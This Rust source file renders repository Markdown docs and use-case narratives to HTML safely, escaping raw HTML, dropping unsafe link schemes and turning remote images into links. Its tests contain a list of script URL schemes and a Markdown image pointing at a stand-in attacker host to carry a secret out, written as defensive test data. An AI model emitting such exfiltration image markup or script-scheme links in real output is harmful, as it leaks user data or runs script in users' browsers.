//! The page of a collected Markdown doc (and the narrative of a use case, WEB-118): the doc rendered to HTML with its raw
//! HTML shown as text, its links of an unsafe scheme dropped (a doc of the
//! repository is not trusted more than the LLM output) and its remote images shown as links, so
//! the page fetches nothing outside the machine (WEB-126), each heading carrying
//! the anchor the links of the item pages point to. A narrative shown inside its page keeps
//! the first two rules, its headings set under the section that holds it, with no anchor, and
//! its relative links led where they lead from its Markdown page (`NarrativeLinks`).

use pulldown_cmark::{html, CowStr, Event, HeadingLevel, LinkType, Options, Parser, Tag, TagEnd};
use retrodoc_docs::ExistingDoc;
use retrodoc_render::{anchor, use_case_path};

use crate::review::Place;
use crate::view::{find_feature, url_path, Site};

pub struct CollectedPage {
    /// From the repository root.
    pub path: String,
    /// The first heading, else the path.
    pub title: String,
    /// The doc rendered, safe to insert as is.
    pub html: String,
}

/// The page of the collected doc at `path`, `None` when no collected doc is there.
#[must_use]
pub fn collected_page(collected: &[ExistingDoc], path: &str) -> Option<CollectedPage> {
    let doc = collected
        .iter()
        .find(|d| d.path.to_string_lossy().replace('\\', "/") == path)?;
    let content = doc.content.replace("\r\n", "\n");
    let (html, title) = render(without_front_matter(&content), Flavour::Doc);
    Some(CollectedPage {
        path: path.to_string(),
        title: title.unwrap_or_else(|| path.to_string()),
        html,
    })
}

/// The HTML of `markdown`, rendered as a collected doc is: raw HTML as text, unsafe links dropped.
pub(crate) fn markdown_html(markdown: &str) -> String {
    render(markdown, Flavour::Doc).0
}

/// Where the relative links of a narrative lead (WEB-123): from the Markdown page of its use
/// case to the collected docs.
pub(crate) struct NarrativeLinks<'a> {
    /// The dirs of the Markdown page, from the repository root; `None` for a section with no
    /// narrative or one the run lacks.
    page_dir: Option<Vec<String>>,
    collected: &'a [ExistingDoc],
}

impl<'a> NarrativeLinks<'a> {
    /// The links of a narrative with no page and no collected doc: its links stay as written.
    #[cfg(test)]
    pub(crate) fn none() -> Self {
        Self {
            page_dir: None,
            collected: &[],
        }
    }

    /// The links of the narrative of the section at `place` of the run `site` serves.
    pub(crate) fn of(site: &'a Site, place: &Place) -> Self {
        let page_dir = match place {
            Place::UseCase {
                domain,
                feature,
                slug,
            } => site.docs().and_then(|docs| {
                let owner = find_feature(docs, domain, feature)?;
                let use_case = docs.use_cases_of(feature).find(|u| &u.slug == slug)?;
                let page = site.links().docs_dir.join(use_case_path(owner, use_case));
                let mut dirs: Vec<String> = Vec::new();
                for part in page.parent()?.components() {
                    match part {
                        std::path::Component::Normal(name) => {
                            dirs.push(name.to_string_lossy().into_owned());
                        }
                        std::path::Component::CurDir => {}
                        _ => return None,
                    }
                }
                Some(dirs)
            }),
            _ => None,
        };
        Self {
            page_dir,
            collected: site.collected(),
        }
    }

    /// Where the relative `url` leads in the interface: the page of the collected doc it resolves
    /// to, its fragment kept; `None` when no collected doc is there.
    fn resolve(&self, url: &str) -> Option<String> {
        let (path, fragment) = url
            .split_once('#')
            .map_or((url, None), |(path, fragment)| (path, Some(fragment)));
        let path = path.split_once('?').map_or(path, |(path, _)| path);
        if path.starts_with('/') {
            return None;
        }
        let mut target = self.page_dir.clone()?;
        for part in path.split('/') {
            // `%2E%2E` is `..` to a browser; a decoded `/` names no file of one segment.
            match percent_decoded(part).as_str() {
                "" | "." => {}
                ".." => {
                    target.pop()?;
                }
                name if name.contains('/') => return None,
                name => target.push(name.to_string()),
            }
        }
        let target = target.join("/");
        self.collected
            .iter()
            .any(|d| d.path.to_string_lossy().replace('\\', "/") == target)
            .then(|| match fragment {
                Some(fragment) => format!("/docs/{}#{fragment}", url_path(&target)),
                None => format!("/docs/{}", url_path(&target)),
            })
    }
}

/// The narrative of a use case rendered as its page and the preview of its edit show it (WEB-118),
/// its line ends and surrounding whitespace cleaned as a save cleans them (SFM-10), its headings
/// under the `h2` of its section with no anchor (WEB-122), its relative links resolved by `links`
/// (WEB-123); `None` when it is blank.
pub(crate) fn narrative_html(narrative: &str, links: &NarrativeLinks) -> Option<String> {
    let narrative = narrative.replace("\r\n", "\n");
    let narrative = narrative.trim();
    (!narrative.is_empty()).then(|| render(narrative, Flavour::Narrative(links)).0)
}

/// What the Markdown is rendered as.
#[derive(Clone, Copy)]
enum Flavour<'a> {
    /// A page of its own: each heading at its level, with its anchor, its relative links kept.
    Doc,
    /// A section inside a page: each heading two levels down, with no anchor (WEB-122), its
    /// relative links resolved (WEB-123).
    Narrative(&'a NarrativeLinks<'a>),
}

/// The HTML of `markdown` and the text of its first heading.
fn render(markdown: &str, flavour: Flavour) -> (String, Option<String>) {
    let options = Options::ENABLE_TABLES | Options::ENABLE_STRIKETHROUGH;
    let mut events = Vec::new();
    let mut title = None;
    let mut open = OpenLinks::default();
    for (event, range) in Parser::new_ext(markdown, options).into_offset_iter() {
        if let Event::Text(text) | Event::Code(text) | Event::Html(text) | Event::InlineHtml(text) =
            &event
        {
            if !text.trim().is_empty() {
                open.text_seen();
            }
        }
        let event = match event {
            Event::Start(Tag::Heading {
                level,
                classes,
                attrs,
                ..
            }) => {
                let text = heading_text(&markdown[range]);
                if title.is_none() && !text.is_empty() {
                    title = Some(text.clone());
                }
                let (level, id) = match flavour {
                    Flavour::Doc => (level, Some(CowStr::from(anchor(&text)))),
                    Flavour::Narrative(_) => (two_levels_down(level), None),
                };
                Event::Start(Tag::Heading {
                    level,
                    id,
                    classes,
                    attrs,
                })
            }
            Event::End(TagEnd::Heading(level)) if matches!(flavour, Flavour::Narrative(_)) => {
                Event::End(TagEnd::Heading(two_levels_down(level)))
            }
            Event::Start(tag @ (Tag::Link { .. } | Tag::Image { .. })) => {
                let Some(tag) = open.start(tag, flavour) else {
                    continue;
                };
                Event::Start(tag)
            }
            Event::End(end @ (TagEnd::Link | TagEnd::Image)) => {
                let Some(end) = open.end(end, &mut events) else {
                    continue;
                };
                Event::End(end)
            }
            Event::Html(raw) | Event::InlineHtml(raw) => Event::Text(raw),
            event => event,
        };
        events.push(event);
    }
    let mut out = String::new();
    html::push_html(&mut out, events.into_iter());
    (out, title)
}

/// The links and images open at a point of the Markdown, and what each of their ends becomes.
#[derive(Default)]
struct OpenLinks<'a> {
    /// Whether each open link is kept.
    links: Vec<bool>,
    images: Vec<ImageEnd<'a>>,
}

/// What the end of an open image becomes.
enum ImageEnd<'a> {
    /// An image of a safe URL, shown as is.
    Kept,
    /// An image of an unsafe URL, shown as its alt text alone (WEB-50).
    Dropped,
    /// A remote image (WEB-126): the end of a link to `url`, or nothing `in_link`, its `url` as its
    /// text while its alt text is `blank`.
    Remote {
        url: CowStr<'a>,
        in_link: bool,
        blank: bool,
    },
}

impl<'a> OpenLinks<'a> {
    /// Some text shown: the alt text of each open remote image is not blank.
    fn text_seen(&mut self) {
        for end in &mut self.images {
            if let ImageEnd::Remote { blank, .. } = end {
                *blank = false;
            }
        }
    }

    /// Whether a link is open around this point: a kept link, or a remote image shown as one.
    fn in_link(&self) -> bool {
        self.links.contains(&true)
            || self
                .images
                .iter()
                .any(|end| matches!(end, ImageEnd::Remote { in_link: false, .. }))
    }

    /// The start of a link or an image as it is shown, `None` when it is shown as its text alone.
    fn start(&mut self, tag: Tag<'a>, flavour: Flavour) -> Option<Tag<'a>> {
        match tag {
            Tag::Link {
                link_type,
                dest_url,
                title,
                id,
            } => {
                // A link inside a remote image shown as a link would nest one link in another.
                let dest_url = if self
                    .images
                    .iter()
                    .any(|end| matches!(end, ImageEnd::Remote { in_link: false, .. }))
                {
                    None
                } else {
                    led(&dest_url, link_type, flavour)
                };
                self.links.push(dest_url.is_some());
                Some(Tag::Link {
                    link_type,
                    dest_url: dest_url?,
                    title,
                    id,
                })
            }
            Tag::Image {
                link_type,
                dest_url,
                title,
                id,
            } if remote(&dest_url) => {
                let in_link = self.in_link();
                let dest_url = remote_href(dest_url);
                self.images.push(ImageEnd::Remote {
                    url: dest_url.clone(),
                    in_link,
                    blank: true,
                });
                (!in_link).then_some(Tag::Link {
                    link_type,
                    dest_url,
                    title,
                    id,
                })
            }
            Tag::Image {
                link_type,
                dest_url,
                title,
                id,
            } => {
                let dest_url = led(&dest_url, link_type, flavour);
                self.images.push(if dest_url.is_some() {
                    ImageEnd::Kept
                } else {
                    ImageEnd::Dropped
                });
                Some(Tag::Image {
                    link_type,
                    dest_url: dest_url?,
                    title,
                    id,
                })
            }
            tag => Some(tag),
        }
    }

    /// The end of a link or an image as it is shown, after the URL of a remote image of blank alt
    /// text pushed to `events`; `None` when it is shown as its text alone.
    fn end(&mut self, end: TagEnd, events: &mut Vec<Event<'a>>) -> Option<TagEnd> {
        match end {
            TagEnd::Link => self.links.pop().unwrap_or(true).then_some(TagEnd::Link),
            TagEnd::Image => match self.images.pop() {
                Some(ImageEnd::Dropped) => None,
                Some(ImageEnd::Remote {
                    url,
                    in_link,
                    blank,
                }) => {
                    if blank {
                        events.push(Event::Text(url));
                    }
                    (!in_link).then_some(TagEnd::Link)
                }
                Some(ImageEnd::Kept) | None => Some(TagEnd::Image),
            },
            end => Some(end),
        }
    }
}

/// `segment` with its `%XX` escapes decoded, as a browser asks for the file; an escape that is
/// not one is kept as written.
fn percent_decoded(segment: &str) -> String {
    let bytes = segment.as_bytes();
    let mut decoded = Vec::with_capacity(bytes.len());
    let mut at = 0;
    while at < bytes.len() {
        let escaped = (bytes[at] == b'%')
            .then(|| segment.get(at + 1..at + 3))
            .flatten()
            .filter(|hex| hex.bytes().all(|b| b.is_ascii_hexdigit()))
            .and_then(|hex| u8::from_str_radix(hex, 16).ok());
        if let Some(byte) = escaped {
            decoded.push(byte);
            at += 3;
        } else {
            decoded.push(bytes[at]);
            at += 1;
        }
    }
    String::from_utf8_lossy(&decoded).into_owned()
}

/// Where a link or an image of `url` leads, `None` when it is shown as its text alone: an unsafe
/// scheme (WEB-50), or a relative URL of a narrative that leads to no collected doc (WEB-123). An
/// email autolink is kept: its `mailto:` is added when it is written.
fn led<'a>(url: &CowStr<'a>, link_type: LinkType, flavour: Flavour) -> Option<CowStr<'a>> {
    if link_type == LinkType::Email {
        return Some(url.clone());
    }
    if !safe_url(url) {
        return None;
    }
    match flavour {
        Flavour::Narrative(links) if scheme(url).is_none() && !url.starts_with('#') => {
            links.resolve(url).map(CowStr::from)
        }
        _ => Some(url.clone()),
    }
}

/// `level` two levels down, `h6` at most: under the `h2` of the section of a narrative.
fn two_levels_down(level: HeadingLevel) -> HeadingLevel {
    match level {
        HeadingLevel::H1 => HeadingLevel::H3,
        HeadingLevel::H2 => HeadingLevel::H4,
        HeadingLevel::H3 => HeadingLevel::H5,
        _ => HeadingLevel::H6,
    }
}

/// `content` without its YAML front matter, by the rule the doc sections are
/// read with (`retrodoc-ingest`, `signals`), so both see the same headings.
fn without_front_matter(content: &str) -> &str {
    let Some(rest) = content.strip_prefix("---\n") else {
        return content;
    };
    rest.split_once("\n---\n")
        .map_or(content, |(_, after)| after)
}

/// The text of a heading as the doc sections name it: its first line without
/// the `#` that open it (`specs/docs-reconciliation.md`).
fn heading_text(source: &str) -> String {
    let line = source.lines().next().unwrap_or_default().trim();
    line.trim_start_matches('#').trim().to_string()
}

/// An image the browser would fetch from another host (WEB-126): the scheme `http` or `https`, or
/// a URL of the scheme of the page (two characters each `/` or `\\`), read as a browser reads it.
fn remote(url: &str) -> bool {
    if let Some(scheme) = scheme(url) {
        return ["http", "https"]
            .iter()
            .any(|s| scheme.eq_ignore_ascii_case(s));
    }
    url.chars()
        .filter(|c| !c.is_ascii_whitespace() && !c.is_control())
        .take(2)
        .filter(|c| matches!(c, '/' | '\\'))
        .count()
        == 2
}

/// The link a remote image leads to: its URL, a `\\` of the two that open a URL of the scheme of the
/// page written `/`, as a browser reads it (the writer of the HTML would escape it to a local path).
fn remote_href(url: CowStr<'_>) -> CowStr<'_> {
    if scheme(&url).is_some() || !url.contains('\\') {
        return url;
    }
    let start = url.trim_start_matches(|c: char| c.is_ascii_whitespace() || c.is_control());
    let rest = start
        .strip_prefix(['/', '\\'])
        .and_then(|rest| rest.strip_prefix(['/', '\\']))
        .unwrap_or(start);
    CowStr::from(format!("//{rest}"))
}

/// A relative URL, or one of the schemes `http`, `https` and `mailto`. The
/// blanks and control characters a browser ignores are ignored too, so
/// `java\tscript:` counts as `javascript:`.
fn safe_url(url: &str) -> bool {
    scheme(url).is_none_or(|scheme| safe_scheme(&scheme))
}

fn safe_scheme(scheme: &str) -> bool {
    ["http", "https", "mailto"]
        .iter()
        .any(|s| scheme.eq_ignore_ascii_case(s))
}

/// The scheme of `url` as a browser reads it, `None` for a relative URL.
fn scheme(url: &str) -> Option<String> {
    let url: String = url
        .chars()
        .filter(|c| !c.is_ascii_whitespace() && !c.is_control())
        .collect();
    let scheme = &url[..url.find(':')?];
    let is_scheme = scheme.starts_with(|c: char| c.is_ascii_alphabetic())
        && scheme
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '-' | '.'));
    is_scheme.then(|| scheme.to_string())
}

#[cfg(test)]
mod tests {
    use super::*;

    // spec: WEB-50 (internal: the variants a browser reads as a scheme)
    #[test]
    fn the_scheme_is_read_as_a_browser_reads_it() {
        for unsafe_url in [
            "javascript:x",
            "JAVASCRIPT:x",
            "java\tscript:x",
            "data:x",
            "vbscript:x",
        ] {
            assert!(!safe_url(unsafe_url), "{unsafe_url}");
        }
        for safe in [
            "other.md",
            "../a.md#b",
            "#top",
            "/x?a=b:c",
            "https://e.com",
            "MAILTO:a@b",
        ] {
            assert!(safe_url(safe), "{safe}");
        }
    }

    // spec: WEB-126 (internal: the answers and proposals of the ask page are rendered by `markdown_html`, the fakes of the ask page would only repeat this through the agent loop)
    #[test]
    fn a_remote_image_of_an_answer_is_shown_as_a_link() {
        let html = markdown_html("See ![the chart](https://evil.example/?q=secret).");
        assert!(!html.contains("<img"), "{html}");
        assert!(
            html.contains("<a href=\"https://evil.example/?q=secret\">the chart</a>"),
            "{html}"
        );
    }

    // spec: WEB-126 (internal: a narrative resolves its relative URLs, a remote one is not resolved)
    #[test]
    fn a_remote_image_of_a_narrative_is_shown_as_a_link() {
        let html = narrative_html("![logo](//cdn.example/a.png)", &NarrativeLinks::none()).unwrap();
        assert_eq!(html, "<p><a href=\"//cdn.example/a.png\">logo</a></p>\n");
    }
}
